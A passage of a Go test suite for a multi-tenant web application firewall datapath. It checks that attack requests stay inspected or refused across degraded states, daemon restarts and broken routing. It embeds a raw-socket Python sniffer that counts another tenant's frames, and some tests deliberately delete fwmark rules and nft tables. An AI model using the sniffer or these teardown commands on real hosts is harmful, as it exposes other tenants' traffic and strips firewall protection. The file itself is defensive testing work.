		wafdExpectAttack(t, phase+": bob", wafdBob, "403")
	}
	healthy("leased")

	// The sender: unvalidated, so refused on the flagged port though alice
	// fails open.
	env.leases("a1")
	env.waitState("alice", degraded)
	dropped := env.stats().Dropped
	wafdExpectAttack(t, "sender unknown, unflagged port", wafdWithPort(wafdAlice, wafdOther), wafdDirect("a1"))
	wafdExpectAttack(t, "sender unknown", wafdAlice, "refused")
	if got := env.stats().Dropped; got <= dropped {
		t.Fatalf("nothing counted as dropped (%d -> %d)", dropped, got)
	}
	// Under detect nothing is ever refused.
	env.setWAF("alice", pb.WafMode_WAF_MODE_DETECT, open)
	env.waitState("alice", degraded)
	wafdExpectAttack(t, "sender unknown, detect", wafdAlice, wafdDirect("a1"))
	env.setWAF("alice", block, open)
	healthy("sender leased again")

	// The same while the network policies cannot be read: that pass stops
	// before it writes veth_policy, and a stale address there would still
	// validate the box.
	env.networkDown.Store(true)
	env.leases("a1")
	env.waitState("alice", degraded)
	wafdExpectAttack(t, "sender unknown, policies unreadable", wafdAlice, "refused")
	env.networkDown.Store(false)
	healthy("policies readable again")

	// The destination: closed keeps refusing, open goes direct.
	env.leases("a2", "b2")
	env.waitState("alice", degraded)
	env.waitState("bob", degraded)
	wafdExpectAttack(t, "destination unknown, closed", wafdBob, "refused")
	wafdExpectAttack(t, "destination unknown, closed, unflagged port", wafdWithPort(wafdBob, wafdOther), wafdDirect("b1"))
	wafdExpectAttack(t, "destination unknown, open", wafdAlice, wafdDirect("a1"))
	healthy("destinations leased again")
}

// A pass that cannot list the boxes cannot vouch for any installed address, so
// the steering is withdrawn: nothing stays for the proxy to dial (#4093).
func TestWAFDatapath_EnforcerCannotListBoxes(t *testing.T) {
	env := wafdStart(t, wafdOptions{hostArmed: true, bridgeNetfilter: true})
	env.startProxy()
	env.setWAF("alice", pb.WafMode_WAF_MODE_BLOCK, pb.WafFailureMode_WAF_FAILURE_MODE_OPEN)
	env.setWAF("bob", pb.WafMode_WAF_MODE_BLOCK, pb.WafFailureMode_WAF_FAILURE_MODE_CLOSED)
	env.waitState("alice", pb.WafPlaneState_WAF_PLANE_STATE_APPLIED)
	env.waitState("bob", pb.WafPlaneState_WAF_PLANE_STATE_APPLIED)
	kept, ok := wafdOpen(t, wafdAlice)
	if !ok || kept.do("benign") != wafdViaProxy {
		t.Fatal("no steered connection to hold open")
	}

	env.inventoryDown.Store(true)
	env.waitState("alice", pb.WafPlaneState_WAF_PLANE_STATE_DEGRADED)
	env.waitState("bob", pb.WafPlaneState_WAF_PLANE_STATE_DEGRADED)
	wafdExpectAttack(t, "withdrawn, open", wafdAlice, wafdDirect("a1"))
	wafdExpectAttack(t, "withdrawn, closed", wafdBob, "refused")
	time.Sleep(time.Second) // the proxy rereads the set every 200ms here
	if got := kept.do("benign"); !strings.HasPrefix(got, "403") {
		t.Fatalf("a request on a held connection after the withdrawal: %q, want 403", got)
	}

	env.inventoryDown.Store(false)
	env.waitState("alice", pb.WafPlaneState_WAF_PLANE_STATE_APPLIED)
	env.waitState("bob", pb.WafPlaneState_WAF_PLANE_STATE_APPLIED)
	wafdExpectAttack(t, "recovered, alice", wafdAlice, "403")
	wafdExpectAttack(t, "recovered, bob", wafdBob, "403")
}

// wafdHandsOff stops repairing the plumbing, so a test can break it.
type wafdHandsOff struct {
	wafSteerHost
	off atomic.Bool
}

func (h *wafdHandsOff) Ensure(ctx context.Context) error {
	if h.off.Load() {
		return nil
	}
	return h.wafSteerHost.Ensure(ctx)
}

// With the fwmark rule and its table gone a diverted SYN is routed toward the
// box it was for. The nft table still keeps it from getting there: the tproxy
// statement gives it a socket, and the kernel forwards no such packet.
func TestWAFDatapath_PolicyRoutingRemoved(t *testing.T) {
	host := &wafdHandsOff{wafSteerHost: newWafHostPlumbing()}
	env := wafdStart(t, wafdOptions{hostArmed: true, bridgeNetfilter: true, host: host})
	wafdSysctl(t, "/proc/sys/net/ipv4/ip_forward", "1")
	env.startProxy()
	env.setWAF("alice", pb.WafMode_WAF_MODE_BLOCK, pb.WafFailureMode_WAF_FAILURE_MODE_CLOSED)
	env.waitState("alice", pb.WafPlaneState_WAF_PLANE_STATE_APPLIED)
	wafdExpectAttack(t, "intact", wafdAlice, "403")

	host.off.Store(true)
	time.Sleep(2 * env.enforcer.interval) // past a pass that was already repairing
	wafdRun(t, "ip", "rule", "del", "fwmark", wafMark+"/"+wafMark, "lookup", wafRouteTableID)
	wafdRun(t, "ip", "route", "flush", "table", wafRouteTableID)
	steered := env.stats().Steered
	wafdExpectAttack(t, "no fwmark rule", wafdAlice, "refused")
	if got := env.stats().Steered; got <= steered {
		t.Fatalf("the refused SYN was not a diverted one (%d -> %d)", steered, got)
	}

	// Control: this host does forward a diverted frame once nothing stops it.
	wafdRun(t, "nft", "delete", "table", "ip", wafNftTableName)
	wafdExpectAttack(t, "no nft table either", wafdAlice, wafdDirect("a1"))
}

// wafdSniffer counts, in the bystander box, the frames carrying the replies of
// alice's server to alice's client. It should never see one.
const wafdSnifferScript = `
import socket, sys, time
src, dst = socket.inet_aton(sys.argv[1]), socket.inet_aton(sys.argv[2])
s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(0x0800))
s.bind(("eth0", 0))
s.settimeout(0.2)
print("ready", flush=True)
n, end = 0, time.time() + float(sys.argv[3])
while time.time() < end:
    try:
        f = s.recv(2048)
    except socket.timeout:
        continue
    if len(f) >= 34 and f[26:30] == src and f[30:34] == dst:
        n += 1
print(n, flush=True)
`

// wafdNoPin leaves the static FDB entry out.
type wafdNoPin struct{ wafSteerHost }

func (wafdNoPin) PinMAC(context.Context, string, net.HardwareAddr) error { return nil }

// A redirected frame never enters the bridge port, so the bridge learns nothing
// from it. Once the box's FDB entry ages out the proxy's replies are flooded to
// every port; the static entry the daemon adds prevents that.
func TestWAFDatapath_BridgeMACAgesOut(t *testing.T) {
	flooded := func(t *testing.T, host wafSteerHost) int {
		env := wafdStart(t, wafdOptions{hostArmed: true, bridgeNetfilter: false, host: host})
		wafdRun(t, "ip", "link", "set", wafdBridge, "type", "bridge", "ageing_time", "100") // 1s
		client, server := wafdSpec("a1"), wafdSpec("a2")
		env.startProxy()
		env.setWAF("alice", pb.WafMode_WAF_MODE_BLOCK, pb.WafFailureMode_WAF_FAILURE_MODE_OPEN)
		env.waitState("alice", pb.WafPlaneState_WAF_PLANE_STATE_APPLIED)
		// No ARP from the client or for it: it would re-teach the bridge.
		wafdIn(t, "a1", "ip", "neigh", "replace", server.ip, "lladdr", server.mac, "dev", "eth0", "nud", "permanent")
		wafdRun(t, "ip", "neigh", "replace", client.ip, "lladdr", client.mac, "dev", wafdBridge, "nud", "permanent")

		conn, ok := wafdOpen(t, wafdAlice)
		if !ok || conn.do("benign") != wafdViaProxy {
			t.Fatal("no steered connection")
		}
		time.Sleep(5 * time.Second) // the entry, if dynamic, ages out

		sniff := exec.Command("ip", "netns", "exec", wafdNS("e1"), "python3", "-c", wafdSnifferScript, server.ip, client.ip, "12") // #nosec G204 -- fixed argv, constant script
		out, err := sniff.StdoutPipe()
		if err != nil {
			t.Fatal(err)
		}
		sniff.Stderr = os.Stderr
		if err := sniff.Start(); err != nil {
			t.Fatal(err)
		}
		r := bufio.NewReader(out)
		if line, err := r.ReadString('\n'); err != nil || line != "ready\n" {
			t.Fatalf("sniffer: %q %v", line, err)
		}
		for range 3 {
			if got := conn.do("benign"); got != wafdViaProxy {
				t.Fatalf("after the ageing time: %q, want %q", got, wafdViaProxy)
			}
			time.Sleep(2 * time.Second)
		}
		line, err := r.ReadString('\n')
		if err != nil {
			t.Fatalf("sniffer: %v", err)
		}
		n, err := strconv.Atoi(strings.TrimSpace(line))
		if err != nil {
			t.Fatalf("sniffer: %q", line)
		}
		if err := sniff.Wait(); err != nil {
			t.Fatal(err)
		}
		t.Logf("fdb:\n%s", wafdRun(t, "bridge", "fdb", "show", "br", wafdBridge))
		return n
	}

	t.Run("without the static entry the replies are flooded", func(t *testing.T) {
		n := flooded(t, wafdNoPin{newWafHostPlumbing()})
		t.Logf("bystander saw %d reply frames", n)
		if n == 0 {
			t.Fatal("the bystander saw nothing: this test cannot tell whether pinning works")
		}
	})
	t.Run("with it the bystander sees nothing", func(t *testing.T) {
		n := flooded(t, newWafHostPlumbing())
		t.Logf("bystander saw %d reply frames", n)
		if n != 0 {
			t.Fatalf("the bystander saw %d reply frames of another tenant", n)
		}
	})
}

// wafdNeverDirect attacks alice's flagged port over and over until done says
// stop, and fails if the attack ever reaches the server.
func wafdNeverDirect(t *testing.T, phase string, done func() bool) {
	t.Helper()
	deadline := time.Now().Add(60 * time.Second)
	for n := 1; ; n++ {
		if got := wafdAttack(t, wafdAlice); got != "refused" && !strings.HasPrefix(got, "403") {
			t.Fatalf("%s: attack %d on a closed tenant's listed port = %q, want it inspected or refused", phase, n, got)
		}
		if done() {
			return
		}
		if time.Now().After(deadline) {
			t.Fatalf("%s: timed out", phase)
		}
	}
}

// wafdOtherTenantIDs is a registry that hands out other ids than the first
// daemon's did, as a standalone daemon's can after a restart.
func wafdOtherTenantIDs(t *testing.T) TenantRegistry {
	t.Helper()
	r := NewMemTenantRegistry()
	for _, earlier := range []string{"zoe", "yan", "eve"} {
		if _, err := r.ID(context.Background(), earlier); err != nil {
			t.Fatal(err)
		}
	}
	return r
}

// A daemon stop or restart leaves a closed tenant's listed ports inspected, or
// refused while the WAF process is down, and never open; steering goes on after
// the daemon is back, with the boxes as they were (#4099).
func TestWAFDatapath_DaemonRestart(t *testing.T) {
	o := wafdOptions{hostArmed: true, bridgeNetfilter: true, pinned: true}
	env := wafdStart(t, o)
	env.startProxy()
	env.setWAF("alice", pb.WafMode_WAF_MODE_BLOCK, pb.WafFailureMode_WAF_FAILURE_MODE_CLOSED)
	env.setWAF("bob", pb.WafMode_WAF_MODE_BLOCK, pb.WafFailureMode_WAF_FAILURE_MODE_OPEN)
	applied := func() {
		t.Helper()
		env.waitState("alice", pb.WafPlaneState_WAF_PLANE_STATE_APPLIED)
		env.waitState("bob", pb.WafPlaneState_WAF_PLANE_STATE_APPLIED)
	}
	applied()
	wafdExpectAttack(t, "before", wafdAlice, "403")
	wafdExpectAttack(t, "before", wafdBob, "403")
	steered, ok := wafdOpen(t, wafdAlice)
	if !ok || steered.do("benign") != wafdViaProxy {
		t.Fatal("before: no steered connection to hold open")
	}
	direct, ok := wafdOpen(t, wafdWithPort(wafdAlice, wafdOther))
	if !ok || direct.do("benign") != wafdDirect("a1") {
		t.Fatal("before: no direct connection to hold open")
	}
	established := func(phase string) {
		t.Helper()
		if got := steered.do("benign"); got != wafdViaProxy {
			t.Fatalf("%s: established steered connection: %q, want %q (not reset)", phase, got, wafdViaProxy)
		}
		if got := steered.do("attack"); !strings.HasPrefix(got, "403") {
			t.Fatalf("%s: attack on the established steered connection: %q, want 403", phase, got)
		}
		if got := direct.do("benign"); got != wafdDirect("a1") {
			t.Fatalf("%s: established direct connection: %q, want %q", phase, got, wafdDirect("a1"))
		}
	}

	// Stopped, with the WAF process running: everything as before.
	env.enforcer.Stop()
	wafdExpectAttack(t, "daemon stopped", wafdAlice, "403")
	wafdExpectAttack(t, "daemon stopped", wafdBob, "403")
	wafdExpectAttack(t, "daemon stopped, unflagged port", wafdWithPort(wafdAlice, wafdOther), wafdDirect("a1"))
	established("daemon stopped")

	// Back, with other tenant ids than the maps of the first one hold.
	env.startDaemonWhile(o, wafdOtherTenantIDs(t), func(started func() bool) {
		wafdNeverDirect(t, "daemon starting", started)
	})
	applied()
	established("daemon back")
	before := env.stats().Steered
	wafdExpectAttack(t, "daemon back", wafdAlice, "403")
	wafdExpectAttack(t, "daemon back", wafdBob, "403")
	if got := env.stats().Steered; got < before+2 {
		t.Fatalf("daemon back: its own programs steered %d connections, want 2: they are not the ones attached", got-before)
	}

	// A daemon that cannot read the WAF policies has nothing flagged in its own
	// maps: the earlier programs stay until it can.
	env.enforcer.Stop()
	env.policiesDown.Store(true)
	env.startDaemon(o, wafdOtherTenantIDs(t))
	wafdExpectAttack(t, "daemon back without its policies", wafdAlice, "403")
	established("daemon back without its policies")
	if got := env.stats().Steered; got != 0 {
		t.Fatalf("daemon back without its policies: its programs steered %d connections, want the earlier programs still attached", got)
	}
	env.policiesDown.Store(false)
	wafdNeverDirect(t, "policies readable again", func() bool { return env.stats().Steered > 0 })
	applied()
	established("policies readable again")

	// Stopped again, and the WAF process down as well: alice is refused, bob
	// goes direct.
	env.stopProxy()
	env.enforcer.Stop()
	wafdExpectAttack(t, "daemon and process stopped", wafdAlice, "refused")
	wafdExpectAttack(t, "daemon and process stopped", wafdBob, wafdDirect("b1"))
	env.startDaemonWhile(o, wafdOtherTenantIDs(t), func(started func() bool) {
		wafdNeverDirect(t, "daemon starting, process down", started)
	})
	env.waitState("alice", pb.WafPlaneState_WAF_PLANE_STATE_DEGRADED)
	wafdExpectAttack(t, "daemon back, process down", wafdAlice, "refused")
	env.startProxy()
	applied()
	wafdExpectAttack(t, "process back", wafdAlice, "403")
	wafdExpectAttack(t, "process back", wafdBob, "403")

	// With the policies gone, a stop detaches and leaves nothing behind.
	for _, tenant := range []string{"alice", "bob"} {
		if err := env.policies.Delete(context.Background(), tenant); err != nil {
			t.Fatal(err)
		}
	}
	wafdEventually(t, "steering removed", func() (bool, string) {
		got := wafdAttack(t, wafdAlice)
		return got == wafdDirect("a1"), got
	})
	env.enforcer.Stop()
	if entries, _ := os.ReadDir(wafdPinDir); len(entries) != 0 {
		t.Fatalf("%d pins left after a stop with nothing steered", len(entries))
	}
	if out, err := exec.Command("nft", "list", "table", "ip", wafNftTableName).CombinedOutput(); err == nil {
		t.Fatalf("nft table left behind:\n%s", out)
	}
}

// The control for TestWAFDatapath_DaemonRestart, and what a host without bpffs
// gets: with nothing pinned, a stop detaches the programs and the closed
// tenant's port is open.
func TestWAFDatapath_DaemonStopWithoutPins(t *testing.T) {
	env := wafdStart(t, wafdOptions{hostArmed: true, bridgeNetfilter: true})
	env.startProxy()
	env.setWAF("alice", pb.WafMode_WAF_MODE_BLOCK, pb.WafFailureMode_WAF_FAILURE_MODE_CLOSED)
	env.waitState("alice", pb.WafPlaneState_WAF_PLANE_STATE_APPLIED)
	wafdExpectAttack(t, "before", wafdAlice, "403")
	env.enforcer.Stop()
	wafdExpectAttack(t, "daemon stopped, nothing pinned", wafdAlice, wafdDirect("a1"))
}
